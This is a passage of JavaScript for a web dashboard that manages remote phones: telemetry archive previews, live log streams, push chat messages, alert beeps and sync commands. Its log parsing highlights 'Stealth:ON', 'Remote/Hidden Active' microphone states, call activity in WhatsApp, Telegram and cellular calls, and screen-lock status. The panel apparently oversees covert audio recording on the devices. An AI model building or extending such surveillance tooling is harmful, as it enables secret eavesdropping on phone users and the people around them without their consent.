            const sRes = await fetch(`${base}sessions/${encodeURIComponent(targetSessionId)}/telemetry-files`, { credentials: 'same-origin' });
            if (sRes.ok) {
                const sData = await sRes.json();
                for (const f of (sData.files || [])) {
                    merged.set(f.name, {
                        ...f,
                        downloadUrl: `${base}sessions/${encodeURIComponent(targetSessionId)}/telemetry-files/${encodeURIComponent(f.name)}`,
                    });
                }
            }
        }

        if (targetClientId) {
            const dRes = await fetch(`${base}devices/${encodeURIComponent(targetClientId)}/telemetry-files`, { credentials: 'same-origin' });
            if (dRes.ok) {
                const dData = await dRes.json();
                for (const f of (dData.files || [])) {
                    merged.set(f.name, {
                        ...f,
                        downloadUrl: `${base}devices/${encodeURIComponent(targetClientId)}/telemetry-files/${encodeURIComponent(f.name)}`,
                    });
                }
            }
        }

        const files = Array.from(merged.values()).sort((a, b) => b.name.localeCompare(a.name));
        if (files.length === 0) {
            listEl.innerHTML = `<span style="color:#6b7280;">No offline telemetry archives uploaded yet${targetClientId ? ` for ${escapeHtml(targetClientId)}` : ''}.</span>`;
            return;
        }

        let html = '<div class="telemetry-files-stack">';
        for (const f of files) {
            const kb = (f.size / 1024).toFixed(1);
            const isLive = /_live\.(txt\.gz|jsonl\.gz)$/i.test(f.name);
            const liveBadge = isLive
                ? '<span class="telemetry-live-pill">LIVE HOUR</span>'
                : '';
            const modStr = f.modified ? ` • ${escapeHtml(formatIST(f.modified))}` : '';
            html += `
                <div class="telemetry-file-row ${isLive ? 'telemetry-file-row--live' : ''}">
                    <div class="telemetry-file-row__info">
                        <div class="telemetry-file-row__name">📄 ${escapeHtml(f.name)}${liveBadge}</div>
                        <div class="telemetry-file-row__meta">${kb} KB${modStr}</div>
                    </div>
                    <div class="telemetry-file-row__actions">
                        <button type="button" data-url="${escapeHtml(f.downloadUrl)}" data-name="${escapeHtml(f.name)}" onclick="viewTelemetryArchiveFromBtn(this)" class="tel-btn tel-btn--view">👁️ Inspect</button>
                        <a href="${escapeHtml(f.downloadUrl)}" download class="tel-btn tel-btn--dl">⬇️ Download</a>
                    </div>
                </div>
            `;
        }
        html += '</div>';
        listEl.innerHTML = html;
    } catch (e) {
        listEl.innerHTML = `<span style="color:#ef4444;">Failed to load telemetry archives: ${escapeHtml(e.message)}</span>`;
    }
}

window.viewTelemetryArchiveFromBtn = function(btn) {
    if (!btn) return;
    return window.viewTelemetryArchive(btn.dataset.url || '', btn.dataset.name || '');
};

function classifyTelemetryArchiveLine(line) {
    const upper = line.toUpperCase();
    const isMicRecoveredOrOn = /STEALTH RECOVERED|MIC ACTIVE|MAIN ACTIVE|HIDDEN ACTIVE|STEALTH:ON|MAIN:ON|REC\s*ON/.test(upper)
        && !/MIC INIT FAILED|IGNORED\(1\)|OS BACKGROUND MIC POLICY/.test(upper);
    if (isMicRecoveredOrOn) return 'rec';
    if (/AUTO.?STOP|ERROR|FAIL|OFFLINE|CRITICAL|4\d°C|5\d°C|LOW BAT/.test(upper)) return 'alert';
    if (/CALL|WHATSAPP|INSTAGRAM|TELEGRAM|ZOOM|MEET|CELLULAR|VOIP|SPEECH|VOICE|AWA|AIG|ATG|ACELL|AMIC/.test(upper)) return 'call';
    if (/BAT|CHARG|USB|AC|WIRELESS|SCREEN|UNLOCK|LOCK|POCKET|DESK/.test(upper)) return 'power';
    return 'normal';
}

function renderTelemetryArchivePreview() {
    const preEl = document.getElementById('telemetry-preview-content');
    const countEl = document.getElementById('telemetry-preview-count');
    if (!preEl) return;

    const raw = state.telemetryPreviewRawText || '';
    if (!raw.trim()) {
        preEl.innerHTML = '<div class="tel-line">(Empty telemetry file)</div>';
        if (countEl) countEl.textContent = '0 lines';
        return;
    }

    const lines = raw.split(/\r?\n/).filter(l => l.trim().length > 0);
    const filter = state.telemetryPreviewFilter || 'all';
    const q = state.telemetryPreviewQuery || '';

    const matched = lines.filter((line) => {
        if (q && !line.toLowerCase().includes(q)) return false;
        if (filter === 'all') return true;
        const kind = classifyTelemetryArchiveLine(line);
        if (filter === 'alerts') return kind === 'alert';
        if (filter === 'calls') return kind === 'call';
        if (filter === 'power') return kind === 'power';
        return true;
    });

    if (countEl) {
        countEl.textContent = matched.length === lines.length
            ? `${lines.length} lines`
            : `${matched.length} / ${lines.length} lines`;
    }

    if (matched.length === 0) {
        preEl.innerHTML = '<div class="tel-line" style="color:#64748b;">No telemetry lines match the current filter.</div>';
        return;
    }

    const slice = matched.length > 600 ? matched.slice(matched.length - 600) : matched;
    const html = slice.map((line) => {
        const kind = classifyTelemetryArchiveLine(line);
        const cls = kind === 'rec'
            ? 'tel-line tel-line--rec'
            : (kind === 'alert'
                ? 'tel-line tel-line--alert'
                : (kind === 'call' ? 'tel-line tel-line--call' : (kind === 'power' ? 'tel-line tel-line--power' : 'tel-line')));
        const parts = line.split(' | ');
        if (parts.length >= 2) {
            const ts = escapeHtml(parts[0]);
            const evt = escapeHtml(parts[1]);
            const rest = escapeHtml(parts.slice(2).join(' | '));
            return `<div class="${cls}"><span class="tel-line__ts">${ts}</span><span class="tel-line__evt">${evt}</span><span>${rest}</span></div>`;
        }
        return `<div class="${cls}">${escapeHtml(line)}</div>`;
    }).join('');

    preEl.innerHTML = html;
    preEl.scrollTop = preEl.scrollHeight;
}

window.viewTelemetryArchive = async function(url, name) {
    const box = document.getElementById('telemetry-preview-box');
    const titleEl = document.getElementById('telemetry-preview-title');
    const preEl = document.getElementById('telemetry-preview-content');
    const countEl = document.getElementById('telemetry-preview-count');
    if (!box || !titleEl || !preEl) return;

    titleEl.textContent = `📄 ${name}`;
    if (countEl) countEl.textContent = '...';
    preEl.innerHTML = '<div class="tel-line" style="color:#94a3b8;">Loading &amp; decompressing telemetry archive...</div>';
    box.style.display = 'block';

    try {
        const sep = url.includes('?') ? '&' : '?';
        const res = await fetch(`${url}${sep}preview=1`, { credentials: 'same-origin' });
        if (!res.ok) throw new Error(`HTTP ${res.status}`);
        const text = await res.text();
        state.telemetryPreviewRawText = text || '';
        renderTelemetryArchivePreview();
    } catch (e) {
        state.telemetryPreviewRawText = '';
        preEl.innerHTML = `<div class="tel-line tel-line--alert">Failed to load preview: ${escapeHtml(e.message)}</div>`;
    }
};

window.copyTelemetryPreview = async function() {
    const preEl = document.getElementById('telemetry-preview-content');
    const text = preEl ? preEl.innerText : state.telemetryPreviewRawText;
    if (!text) return;
    try {
        await navigator.clipboard.writeText(text);
        showToast('📋 Telemetry archive lines copied', 'success');
    } catch {
        showToast('Copy failed — select text manually', 'error');
    }
};

window.closeTelemetryPreview = function() {
    const box = document.getElementById('telemetry-preview-box');
    if (box) box.style.display = 'none';
};

window.syncTelemetryNow = async function() {
    const clientId = ui.telemetryDeviceSelect?.value
        || ui.remoteClientSelect?.value
        || state.currentSession?.client_name
        || '';
    if (!clientId) {
        showToast('Select a device first to sync telemetry', 'error');
        return;
    }
    try {
        const res = await fetch('/api/v1/broadcasts/sync-telemetry', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ client_id: clientId }),
        });
        const data = await res.json();
        if (res.ok && data.delivered_via_socket) {
            showToast(`📤 Requested live + offline telemetry sync from ${clientId}`, 'success');
        } else {
            showToast(`Device ${clientId} is offline — will auto-sync on WebSocket reconnect`, 'info');
        }
    } catch (e) {
        showToast(`Telemetry sync request failed: ${e.message}`, 'error');
    }
};

window.refreshTelemetryFiles = function() {
    loadTelemetryFiles(state.currentSession?.session_id || null, ui.telemetryDeviceSelect?.value || '');
};

function liveLogEscapeHtml(text) {
    return String(text)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;');
}

function liveLogTagColor(tag, level, category) {
    if (level === 'error') return '#f87171';
    if (level === 'warn') return '#fbbf24';
    if (category === 'telemetry') {
        return tag === 'heartbeat' ? '#f472b6' : '#c084fc';
    }
    switch (tag) {
        case 'broadcast': return '#34d399';  // sessions & audio chunks
        case 'ws': return '#a78bfa';          // websocket / device events
        case 'heartbeat': return '#f472b6';   // heartbeat telemetry
        case 'api':
        case 'req': return '#7dd3fc';         // http requests
        case 'hls': return '#fbbf24';         // ffmpeg / hls
        case 'storage':
        case 'database':
        case 'server': return '#9ca3af';
        default: return '#8b8b9e';
    }
}

function classifyLiveLogCategory(entry) {
    if (entry && entry.category) return entry.category;
    const tag = entry?.tag || '';
    const msg = entry?.message || '';
    if (tag === 'heartbeat') return 'telemetry';
    if (tag === 'ws') {
        if (msg.includes('Telemetry from ') || msg.includes('Control event')) {
            return 'telemetry';
        }
        return 'device';
    }
    if (tag === 'broadcast') {
        return 'device';
    }
    if (tag === 'hls') return 'device';
    if (tag === 'api' || tag === 'req') return 'http';
    return 'system';
}

function liveLogMatchesFilter(entry, tab = liveLogState.filter) {
    const cat = classifyLiveLogCategory(entry);
    let catOk = true;
    if (tab === 'telemetry') catOk = (cat === 'telemetry');
    else if (tab === 'device') catOk = (cat === 'device');
    else if (tab === 'issues') catOk = (entry.level === 'error' || entry.level === 'warn');
    else if (tab === 'http') catOk = (cat === 'http');

    if (!catOk) return false;
    if (liveLogState.searchQuery) {
        const q = liveLogState.searchQuery;
        const text = `${entry.tag || ''} ${entry.message || ''}`.toLowerCase();
        return text.includes(q);
    }
    return true;
}

function liveLogFormatTime(ts) {
    try {
        return new Date(ts).toLocaleTimeString('en-IN', {
            timeZone: 'Asia/Kolkata',
            hour12: false,
            hour: '2-digit', minute: '2-digit', second: '2-digit',
        });
    } catch (e) {
        return '';
    }
}

function formatTelemetryLogMessageHtml(message) {
    const clean = message.replace(/^Telemetry from\s+/i, '');
    const colonIdx = clean.indexOf(': ');
    if (colonIdx <= 0) {
        return `<span style="color:#e9d5ff;">${liveLogEscapeHtml(clean)}</span>`;
    }
    const dev = clean.slice(0, colonIdx);
    const body = clean.slice(colonIdx + 2);
    const isMainOnly = /Stealth:OFF\b/i.test(body) && /Main:ON\b/i.test(body);
    const isAnyMicOn = /●\s*REC\s*ON|🎙️\s*Rec:ON|Stealth:ON|Main:ON/i.test(body);
    const parts = body.split(/\s*\|\s*/).map((seg) => {
        const s = seg.trim();
        let cls = 'livelog-seg';
        if (/^●\s*REC\s*ON/i.test(s) || /^🎙️\s*Rec:ON/i.test(s)) {
            cls = isMainOnly ? 'livelog-rec livelog-rec--yellow' : 'livelog-rec livelog-rec--green';
        } else if (/^●\s*REC\s*OFF/i.test(s) || /^🎙️\s*Rec:OFF/i.test(s)) {
            cls = 'livelog-rec livelog-rec--red';
        } else if (/^●\s*MAIN\s*ON/i.test(s) || /^📱\s*Main:ON/i.test(s)) {
            cls = 'livelog-rec livelog-rec--yellow';
        } else if (/^(?:Stealth:ON|Main:ON|🟢\s*(?:Mic|Main)\s*Active|🕵️\s*Remote\/Hidden\s*Active)/i.test(s)) {
            cls = 'livelog-rec livelog-rec--green';
        } else if (/^📞\s*(?!Idle\b).+/i.test(s)) {
            cls = 'livelog-rec livelog-rec--purple';
        } else if (/^⚪\s*ON\s*\(Unlocked\)/i.test(s) || /^📱\s*ON\s*\(Unlocked\)/i.test(s)) {
            cls += ' livelog-seg--scr-on';
        } else if (/^🔵\s*ON\s*\(Locked\)/i.test(s) || /^📱\s*ON\s*\(Locked\)/i.test(s)) {
            cls += ' livelog-seg--scr-lock';
        } else if (/^🌑\s*Screen\s*OFF/i.test(s)) {
            cls += ' livelog-seg--scr-off';
        } else if (/^Err:|AUTO-STOP/i.test(s)) {
            cls = (isAnyMicOn && /Stealth recovered|Mic Active/i.test(s))
                ? 'livelog-rec livelog-rec--green'
                : 'livelog-rec livelog-rec--maroon';
        }
        return `<span class="${cls}">${liveLogEscapeHtml(s)}</span>`;
    });
    return `<span class="livelog-dev">${liveLogEscapeHtml(dev)}:</span>${parts.join('<span class="livelog-sep">|</span>')}`;
}

function createLiveLogRow(entry) {
    const row = document.createElement('div');
    const rawMsg = String(entry.message || '');
    const escapedTag = String(entry.tag || '').replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
    const cleanMsg = escapedTag
        ? rawMsg.replace(new RegExp(`^\\s*\\[${escapedTag}\\]\\s*`), '')
        : rawMsg;

    let rowStateClass = '';
    const isMicOnRow = /●\s*REC\s*ON|🎙️\s*Rec:ON|Stealth:ON|Main:ON|🟢\s*(?:Mic|Main)\s*Active/i.test(cleanMsg);
    if (isMicOnRow && entry.level !== 'error') {
        rowStateClass = ' livelog-row--rec';
    } else if (entry.level === 'error' || /\bErr:|AUTO-STOP/i.test(cleanMsg)) {
        rowStateClass = ' livelog-row--err';
    } else if (/📞\s*(?!Idle\b)[^|]+/i.test(cleanMsg)) {
        rowStateClass = ' livelog-row--call';
    } else if (/●\s*REC\s*OFF|🎙️\s*Rec:OFF/i.test(cleanMsg)) {
        rowStateClass = ' livelog-row--stop';
    }
    row.className = `livelog-row${rowStateClass}`;

    const category = classifyLiveLogCategory(entry);
    const tagColor = liveLogTagColor(entry.tag, entry.level, category);
    const time = liveLogFormatTime(entry.ts);
    const msgColor = tagColor === '#f87171'
        ? '#fca5a5'
        : (tagColor === '#fbbf24' ? '#fde68a' : (category === 'telemetry' ? '#e9d5ff' : '#c9c9d9'));

    const bodyHtml = (category === 'telemetry' && entry.tag === 'ws' && /^Telemetry from\s+/i.test(cleanMsg))
        ? formatTelemetryLogMessageHtml(cleanMsg)
        : `<span style="color:${msgColor};">${liveLogEscapeHtml(cleanMsg)}</span>`;

    row.innerHTML =
        `<span class="livelog-ts">${liveLogEscapeHtml(time)}</span>` +
        `<span class="livelog-tag" style="color:${tagColor};">[${liveLogEscapeHtml(entry.tag)}]</span>` +
        `${bodyHtml}`;
    return row;
}

function liveLogUpdateTabCounts() {
    // Do NOT preload or count inactive tabs — show count for the currently loaded tab only
    const activeTab = liveLogState.filter || 'telemetry';
    const map = {
        telemetry: 'log-count-telemetry',
        device: 'log-count-device',
        issues: 'log-count-issues',
        http: 'log-count-http',
        all: 'log-count-all',
    };
    const activeEl = document.getElementById(map[activeTab]);
    if (activeEl) {
        activeEl.textContent = String(liveLogState.entries.length);
    }
}

function liveLogEmptyMessage(tab) {
    if (liveLogState.searchQuery) {
        return `🔍 No matching lines for "${liveLogState.searchQuery}" in this tab.`;
    }
    switch (tab) {
        case 'telemetry': return '📡 Waiting for live telemetry events... (Other logs load only when you click their tab)';
        case 'device': return '🎙️ No device/audio/command logs in this view yet.';
        case 'issues': return '✅ No warnings or errors recorded.';
        case 'http': return '🌐 No HTTP / API request logs yet.';
        default: return '📋 Waiting for server logs...';
    }
}

function liveLogStoreEntry(entry) {
    if (!entry) return false;
    if (entry.id != null && liveLogState.seenIds.has(entry.id)) return false;
    if (entry.id != null) liveLogState.seenIds.add(entry.id);
    liveLogState.entries.push(entry);

    if (liveLogState.entries.length > LIVELOG_MAX_ENTRIES) {
        const [removed] = liveLogState.entries.splice(0, liveLogState.entries.length - LIVELOG_MAX_ENTRIES);
        if (removed && removed.id != null) liveLogState.seenIds.delete(removed.id);
    }
    return true;
}

function liveLogRebuildBox() {
    const box = document.getElementById('livelog-box');
    if (!box) return;

    const matched = liveLogState.entries.filter(e => liveLogMatchesFilter(e, liveLogState.filter));
    const slice = matched.length > LIVELOG_MAX_LINES ? matched.slice(matched.length - LIVELOG_MAX_LINES) : matched;

    box.innerHTML = '';
    if (slice.length === 0) {
        const empty = document.createElement('div');
        empty.className = 'livelog-empty';
        empty.textContent = liveLogEmptyMessage(liveLogState.filter);
        box.appendChild(empty);
    } else {
        const frag = document.createDocumentFragment();
        for (const entry of slice) {
            frag.appendChild(createLiveLogRow(entry));
        }
        box.appendChild(frag);
    }

    const countEl = document.getElementById('livelog-count');
    if (countEl) countEl.textContent = `${slice.length} lines`;
    liveLogUpdateTabCounts();

    if (liveLogState.autoScroll && !liveLogState.paused) {
        box.scrollTop = box.scrollHeight;
    }
}

function liveLogRenderEntry(entry) {
    if (!liveLogStoreEntry(entry)) return null;
    liveLogUpdateTabCounts();

    if (!liveLogMatchesFilter(entry, liveLogState.filter)) return null;

    const box = document.getElementById('livelog-box');
    if (!box) return null;

    const emptyHint = box.querySelector('.livelog-empty');
    if (emptyHint) emptyHint.remove();

    const row = createLiveLogRow(entry);
    box.appendChild(row);

    while (box.childElementCount > LIVELOG_MAX_LINES) {
        box.removeChild(box.firstChild);
    }

    liveLogState.lineCount++;
    const countEl = document.getElementById('livelog-count');
    if (countEl) countEl.textContent = `${box.childElementCount} lines`;

    if (liveLogState.autoScroll && !liveLogState.paused) {
        box.scrollTop = box.scrollHeight;
    }
    return row;
}

function liveLogFlushPending() {
    if (liveLogState.pending.length === 0) return;
    const items = liveLogState.pending.splice(0, liveLogState.pending.length);
    for (const entry of items) {
        liveLogRenderEntry(entry);
    }
    if (liveLogState.autoScroll) {
        const box = document.getElementById('livelog-box');
        if (box) box.scrollTop = box.scrollHeight;
    }
}

function liveLogSetStatus(text, color) {
    const el = document.getElementById('livelog-status');
    if (el) {
        el.textContent = text;
        el.style.background = `${color}22`;
        el.style.color = color;
        el.style.border = `1px solid ${color}55`;
    }
}

function connectLiveLogStream(category) {
    const box = document.getElementById('livelog-box');
    if (!box) return;

    const base = liveLogApiBase();
    if (liveLogState.es) {
        try { liveLogState.es.close(); } catch (e) { /* ignore */ }
        liveLogState.es = null;
    }

    liveLogState.entries = [];
    liveLogState.seenIds.clear();
    liveLogState.pending = [];
    box.innerHTML = `<div class="livelog-empty">Loading ${liveLogEscapeHtml(category)} stream...</div>`;
    liveLogSetStatus('CONNECTING', '#fbbf24');

    const pauseBtn = document.getElementById('livelog-pause');
    if (pauseBtn && liveLogState.paused) {
        liveLogState.paused = false;
        pauseBtn.textContent = '⏸ Pause';
        pauseBtn.style.background = 'rgba(125, 211, 252, 0.12)';
        pauseBtn.style.color = '#7dd3fc';
    }
    document.getElementById('livelog-box')?.classList.remove('livelog-box--paused');

    let es;
    try {
        es = new EventSource(`${base}live-logs?category=${encodeURIComponent(category)}`);
    } catch (e) {
        liveLogSetStatus('UNSUPPORTED', '#f87171');
        return;
    }
    liveLogState.es = es;

    es.onopen = () => liveLogSetStatus('● LIVE', '#34d399');
    es.onerror = () => {
        if (liveLogState.es === es) liveLogSetStatus('RECONNECTING…', '#fbbf24');
    };

    es.onmessage = (event) => {
        if (liveLogState.es !== es) return;
        let data;
        try {
            data = JSON.parse(event.data);
        } catch (e) {
            return;
        }

        if (data.type === 'buffer' && Array.isArray(data.entries)) {
            for (const entry of data.entries) liveLogStoreEntry(entry);
            liveLogRebuildBox();
            liveLogSetStatus('● LIVE', '#34d399');
        } else if (data.type === 'log' && data.entry) {
            if (liveLogState.paused) {
                liveLogState.pending.push(data.entry);
                if (liveLogState.pending.length > 250) liveLogState.pending.shift();
                const btn = document.getElementById('livelog-pause');
                if (btn) btn.textContent = `▶ Resume (+${liveLogState.pending.length})`;
            } else {
                liveLogRenderEntry(data.entry);
            }
        }
    };
}

function initLiveLogs() {
    const box = document.getElementById('livelog-box');
    if (!box) return;

    const base = liveLogApiBase();
    // Initial load fetches Telemetry ONLY — other categories lazy-load on tab click
    connectLiveLogStream(liveLogState.filter || 'telemetry');

    // ── Tabs (Telemetry default; other tabs lazy-load on click) ──
    const tabButtons = document.querySelectorAll('#livelog-tabs .log-tab[data-tab]');
    tabButtons.forEach((btn) => {
        btn.addEventListener('click', () => {
            const tab = btn.dataset.tab || 'telemetry';
            if (tab === liveLogState.filter) return;
            liveLogState.filter = tab;
            tabButtons.forEach((b) => {
                const isActive = b === btn;
                b.classList.toggle('active', isActive);
                b.setAttribute('aria-selected', isActive ? 'true' : 'false');
            });
            connectLiveLogStream(tab);
        });
    });

    // ── Keyword Search ──
    const searchInput = document.getElementById('livelog-search');
    if (searchInput) {
        searchInput.addEventListener('input', () => {
            liveLogState.searchQuery = searchInput.value.trim().toLowerCase();
            liveLogRebuildBox();
        });
    }

    // ── Controls ──
    const pauseBtn = document.getElementById('livelog-pause');
    if (pauseBtn) {
        pauseBtn.addEventListener('click', () => {
            liveLogState.paused = !liveLogState.paused;
            pauseBtn.textContent = liveLogState.paused
                ? (liveLogState.pending.length > 0 ? `▶ Resume (+${liveLogState.pending.length})` : '▶ Resume')
                : '⏸ Pause';
            pauseBtn.style.background = liveLogState.paused
                ? 'rgba(251, 191, 36, 0.15)'
                : 'rgba(125, 211, 252, 0.12)';
            pauseBtn.style.color = liveLogState.paused ? '#fde68a' : '#7dd3fc';
            document.getElementById('livelog-box')?.classList.toggle('livelog-box--paused', liveLogState.paused);
            if (!liveLogState.paused) liveLogFlushPending();
        });
    }

    const autoBtn = document.getElementById('livelog-autoscroll');
    if (autoBtn) {
        autoBtn.addEventListener('click', () => {
            liveLogState.autoScroll = !liveLogState.autoScroll;
            autoBtn.textContent = `⬇ Auto-scroll: ${liveLogState.autoScroll ? 'ON' : 'OFF'}`;
            autoBtn.style.color = liveLogState.autoScroll ? '#6ee7b7' : '#9ca3af';
            if (liveLogState.autoScroll) box.scrollTop = box.scrollHeight;
        });
    }

    const wrapBtn = document.getElementById('livelog-wrap');
    if (wrapBtn) {
        liveLogState.wrap = false;
        box.classList.toggle('livelog-box--nowrap', true);
        wrapBtn.textContent = '↩ Wrap: OFF';
        wrapBtn.addEventListener('click', () => {
            liveLogState.wrap = !liveLogState.wrap;
            box.classList.toggle('livelog-box--nowrap', !liveLogState.wrap);
            wrapBtn.textContent = `↩ Wrap: ${liveLogState.wrap ? 'ON' : 'OFF'}`;
        });
    }

    const copyBtn = document.getElementById('livelog-copy');
    if (copyBtn) {
        copyBtn.addEventListener('click', () => {
            const matched = liveLogState.entries.filter(e => liveLogMatchesFilter(e, liveLogState.filter));
            const text = matched.map(e => `${liveLogFormatTime(e.ts)} [${e.tag}] ${e.message}`).join('\n');
            if (!text) {
                showToast('No visible log lines to copy', 'info');
                return;
            }
            if (navigator.clipboard) {
                navigator.clipboard.writeText(text).then(() => showToast(`Copied ${matched.length} log line(s)`, 'success'));
            }
        });
    }

    const clearBtn = document.getElementById('livelog-clear');
    if (clearBtn) {
        clearBtn.addEventListener('click', () => {
            liveLogState.entries = [];
            liveLogState.seenIds.clear();
            liveLogState.pending = [];
            liveLogRebuildBox();
        });
    }

    // Download the FULL persistent log history (rotated files on the server,
    // oldest first / newest last) — much more than the in-memory buffer.
    const dlBtn = document.getElementById('livelog-download');
    if (dlBtn) {
        dlBtn.addEventListener('click', () => {
            try {
                window.open(`${base}live-logs/download`, '_blank');
            } catch (e) { /* ignore popup blockers */ }
        });
    }

    const collapseBtn = document.getElementById('livelog-collapse');
    if (collapseBtn) {
        collapseBtn.addEventListener('click', () => {
            liveLogState.collapsed = !liveLogState.collapsed;
            box.style.display = liveLogState.collapsed ? 'none' : 'block';
            collapseBtn.textContent = liveLogState.collapsed ? '▸ Open' : '▾ Hide';
        });
    }
}

document.addEventListener('DOMContentLoaded', () => {
    try { initLiveLogs(); } catch (e) { console.warn('Live logs init failed:', e); }
    try { initChatAndAlertControls(); } catch (e) { console.warn('Chat & alert init failed:', e); }
    try { initSimEventsPanel(); } catch (e) { console.warn('SIM events panel init failed:', e); }
});

// ════════════════════════════════════════════════════════════════════════════
// TWO-WAY NOTIFICATION CHAT & ALARM BEEP ALERT
// ════════════════════════════════════════════════════════════════════════════

const chatState = {
    messages: [],
    clientId: '',
};

function renderChatMessages() {
    const box = document.getElementById('chat-messages-box');
    if (!box) return;
    box.innerHTML = '';
    if (!chatState.clientId) {
        const empty = document.createElement('div');
        empty.style.cssText = 'color: #64748b; text-align: center; padding: 14px 0;';
        empty.textContent = 'Select a target device to view or send messages';
        box.appendChild(empty);
        return;
    }
    if (!chatState.messages.length) {
        const empty = document.createElement('div');
        empty.style.cssText = 'color: #64748b; text-align: center; padding: 14px 0;';
        empty.textContent = 'No messages yet — send one to show it on the phone notification panel.';
        box.appendChild(empty);
        return;
    }
    chatState.messages.forEach((m) => {
        const isOut = m.direction === 'out';
        const row = document.createElement('div');
        row.style.cssText = `display:flex; flex-direction:column; align-items:${isOut ? 'flex-end' : 'flex-start'};`;
        const bubble = document.createElement('div');
        bubble.style.cssText = isOut
            ? 'max-width:85%; padding:6px 10px; border-radius:10px 10px 2px 10px; background:rgba(16,185,129,0.22); border:1px solid rgba(16,185,129,0.45); color:#ecfdf5;'
            : 'max-width:85%; padding:6px 10px; border-radius:10px 10px 10px 2px; background:rgba(59,130,246,0.22); border:1px solid rgba(59,130,246,0.45); color:#eff6ff;';
        bubble.textContent = m.text || '';
        const meta = document.createElement('div');
        meta.style.cssText = 'font-size:0.68rem; color:#64748b; margin-top:2px;';
        const timeStr = m.created_at ? new Date(m.created_at).toLocaleTimeString('en-IN', { timeZone: 'Asia/Kolkata', hour12: false }) : '';
        meta.textContent = `${m.sender || (isOut ? 'You' : chatState.clientId)} ${timeStr ? '· ' + timeStr : ''}`;
        row.appendChild(bubble);
        row.appendChild(meta);
        box.appendChild(row);
    });
    box.scrollTop = box.scrollHeight;
}

function handleIncomingChatMessageEvent(msg) {
    if (!msg || !msg.client_id) return;
    if (msg.direction === 'in') {
        showToast(`💬 Reply from ${msg.client_id}: ${msg.text}`, 'info');
    }
    const activeCid = ui.remoteClientSelect?.value || '';
    if (!activeCid || activeCid !== msg.client_id) return;
    if (chatState.messages.some((m) => m.message_id === msg.message_id)) return;
    chatState.clientId = activeCid;
    chatState.messages.push(msg);
    renderChatMessages();
}

async function loadChatMessages(clientId) {
    chatState.clientId = clientId || '';
    chatState.messages = [];
    if (!clientId) {
        renderChatMessages();
        return;
    }
    try {
        const res = await fetch(`${API_DASHBOARD}/messages?client_id=${encodeURIComponent(clientId)}&limit=100`);
        if (res.ok) {
            const data = await res.json();
            chatState.messages = Array.isArray(data.messages) ? data.messages : [];
        }
    } catch (_) { }
    renderChatMessages();
}

async function sendChatMessage() {
    const clientId = ui.remoteClientSelect?.value || '';
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }
    const input = document.getElementById('chat-message-input');
    const senderInput = document.getElementById('chat-sender-input');
    const text = (input?.value || '').trim();
    const sender = (senderInput?.value || 'Support').trim() || 'Support';
    if (!text) return;

    try {
        const res = await fetch(`${API_DASHBOARD}/messages`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ client_id: clientId, sender, text }),
        });
        if (res.ok) {
            const data = await res.json();
            if (input) input.value = '';
            if (data.message) handleIncomingChatMessageEvent(data.message);
            showToast(
                data.delivered_via_socket
                    ? `💬 Message pushed to ${clientId} notification panel`
                    : `⏳ Device offline — message saved to history`,
                data.delivered_via_socket ? 'success' : 'info'
            );
        } else {
            const err = await res.json().catch(() => ({ message: res.statusText }));
            showToast(`Chat error: ${err.message}`, 'error');
        }
    } catch (_) {
        showToast('Failed to send chat message', 'error');
    }
}

async function loadAlertSounds() {
    const sel = document.getElementById('alert-sound-select');
    if (!sel) return;
    const prev = sel.value;
    try {
        const res = await fetch(`${API_DASHBOARD}/alert-sounds`);
        if (!res.ok) return;
        const data = await res.json();
        sel.innerHTML = '';
        const defOpt = document.createElement('option');
        defOpt.value = '';
        defOpt.textContent = 'Default: Beep-Beep';
        sel.appendChild(defOpt);
        (data.sounds || []).forEach((s) => {
            const opt = document.createElement('option');
            opt.value = s.url;
            opt.textContent = s.filename;
            sel.appendChild(opt);
        });
        if (prev && Array.from(sel.options).some((o) => o.value === prev)) {
            sel.value = prev;
        }
    } catch (_) { }
}

async function sendAlertBeep(setAsDefault = false) {
    const clientId = ui.remoteClientSelect?.value || '';
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }
    const soundUrl = document.getElementById('alert-sound-select')?.value || '';
    const repeat = parseInt(document.getElementById('alert-repeat-select')?.value || '2', 10) || 2;
    const rawVol = parseInt(document.getElementById('alert-volume-slider')?.value ?? '80', 10);
    const volumePct = Number.isFinite(rawVol) ? Math.min(Math.max(rawVol, 0), 100) : 80;
    const vibrate = document.getElementById('alert-vibrate-check')?.checked !== false;

    try {
        const res = await fetch(`${API_DASHBOARD}/alert-beep`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                client_id: clientId,
                sound_url: soundUrl,
                repeat,
                volume_pct: volumePct,
                vibrate,
                set_default: setAsDefault,
            }),
        });
        if (res.ok) {
            const data = await res.json();
            showToast(
                data.delivered_via_socket
                    ? `🔔 Alert beep sent (${repeat}x @ ${volumePct}%) to ${clientId}${setAsDefault ? ' & saved as default' : ''}`
                    : `⏳ Device offline — alert not delivered live${setAsDefault ? ' (default sound & volume saved)' : ''}`,
                data.delivered_via_socket ? 'success' : 'info'
            );
        } else {
            const err = await res.json().catch(() => ({ message: res.statusText }));
            showToast(`Alert error: ${err.message}`, 'error');
        }
    } catch (_) {
        showToast('Failed to send alert beep', 'error');
    }
}

async function uploadAlertSoundFile(file) {
    if (!file) return;
    const formData = new FormData();
    formData.append('file', file);
    try {
        const res = await fetch(`${API_DASHBOARD}/alert-sound`, {
            method: 'POST',
            body: formData,
        });
        if (res.ok) {
            const data = await res.json();
            await loadAlertSounds();
            const sel = document.getElementById('alert-sound-select');
            if (sel && data.sound?.url) sel.value = data.sound.url;
            showToast(`🔔 Uploaded alert sound: ${data.sound?.filename || file.name}`, 'success');
        } else {
            const err = await res.json().catch(() => ({ message: res.statusText }));
            showToast(`Upload failed: ${err.message}`, 'error');
        }
    } catch (_) {
        showToast('Failed uploading alert sound', 'error');
    }
}

function initChatAndAlertControls() {
    document.getElementById('btn-chat-send')?.addEventListener('click', sendChatMessage);
    document.getElementById('chat-message-input')?.addEventListener('keydown', (e) => {
        if (e.key === 'Enter') {
            e.preventDefault();
            sendChatMessage();
        }
    });
    const volSlider = document.getElementById('alert-volume-slider');
    const volLabel = document.getElementById('alert-volume-value');
    if (volSlider && volLabel) {
